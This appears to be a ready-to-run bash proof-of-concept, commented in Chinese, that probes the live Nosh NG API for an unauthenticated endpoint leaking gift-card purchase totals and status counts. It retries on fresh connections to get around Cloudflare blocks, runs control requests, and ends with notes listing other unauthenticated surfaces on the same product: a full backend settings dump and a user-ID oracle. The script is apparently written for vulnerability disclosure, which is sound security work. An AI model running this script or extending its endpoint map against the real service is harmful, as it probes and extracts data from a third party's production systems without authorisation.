#!/usr/bin/env bash
# Nosh NG (usenosh.com) GET /v2/gcp/reference/{reference}/purchase 未认证业务统计泄露
# 用法: bash usenosh_gcp_reference_purchase_unauth.sh [api_base] [front_origin]
# 例:   bash usenosh_gcp_reference_purchase_unauth.sh https://api.usenosh.com https://usenosh.com
#
# 判据:
#   本路由  200 {"success":true,"message":"data fetched", giftCardPurchases:[...], totalGiftCardPurchases:N, totalPages:M}  <== 命中
#   对照组  GET /v2/gcp/purchases 匿名 401 unauthenticated / 低权 403 not authorized
#   403 / CF 挑战页 -> 连接被拦, 不是有效态, 换新连接重试

set -u
BASE="${1:-https://api.usenosh.com}"
ORIGIN="${2:-https://usenosh.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

req() { # $1=url  -> 打印 body + 末尾标记 http code
  local url="$1" out code body
  out="$(curl -sS -k --http1.1 --noproxy '*' -m 25 \
      "$url" \
      -H "Origin: $ORIGIN" -H "Referer: $ORIGIN/" \
      -H 'Accept: application/json, text/plain, */*' \
      -H "User-Agent: $UA" \
      -w '\n__CODE__%{http_code}' 2>/dev/null)"
  code="${out##*__CODE__}"
  body="${out%$'\n'__CODE__*}"
  printf '%s\n<-- HTTP %s\n' "$body" "$code"
}

req_retry() { # Cloudflare 间歇 403: 换新连接重试到非 403
  local url="$1" i out code
  for i in 1 2 3 4 5 6; do
    out="$(curl -sS -k --http1.1 --noproxy '*' -m 25 "$url" \
        -H "Origin: $ORIGIN" -H "Referer: $ORIGIN/" \
        -H 'Accept: application/json' -H "User-Agent: $UA" \
        -w '\n__CODE__%{http_code}' 2>/dev/null)"
    code="${out##*__CODE__}"
    case "$code" in 403|000) sleep "$i"; continue;; esac
    printf '%s\n<-- HTTP %s (attempt %s)\n' "${out%$'\n'__CODE__*}" "$code" "$i"
    return
  done
  printf 'BLOCKED_AFTER_RETRIES (last=%s)\n' "$code"
}

echo "== 0) 基线: 任意 reference 打 reference/purchase (全匿名) =="
req_retry "$BASE/v2/gcp/reference/abc/purchase"

echo
echo "== 1) reference 参数未进查询: 换 ZZZ9999, 响应应与上一步一致 =="
req_retry "$BASE/v2/gcp/reference/ZZZ9999/purchase"

echo
echo "== 2) 分页参数被忽略: limit/currentPage 无变化 =="
req_retry "$BASE/v2/gcp/reference/abc/purchase?limit=5&currentPage=2"

echo
echo "== 3) 阴性对照: 正规列表受鉴权保护 =="
req "$BASE/v2/gcp/purchases?currentPage=1&limit=5"
#   -> HTTP 401 {"success":false,"message":"unauthenticated, please try logging in again"}
#   带低权 user 会话 -> HTTP 403 {"message":"You are not authorized to perform this action."}

cat <<'NOTE'
== 判定逻辑 ==
· 步骤 0 返回 200 + totalGiftCardPurchases 且步骤 1/2 响应字节级一致
  => 路径参数与分页均未进入查询, 该路由直接下发了全局统计
· 步骤 3 匿名 401 (低权 403)
  => 同类购买数据本身受保护, 泄露发生在 reference 路由, 属缺鉴权而非数据公开
· 泄露字段: totalGiftCardPurchases, totalPages, giftCardPurchases[10]{status}
  => 业务规模与审核状态分布, 不含 PII, 严重度 low

== 同产品其它已确认未授权面(可交叉确认完整 API 面) ==
GET  /v2/settings                       -> 匿名 200 全量后台配置
GET  /v2/{kyc|transactions|notifications|refills|ghs|gcp/purchases}/user/{id}
                                        -> 400 no such user / 401 三态 userId oracle
NOTE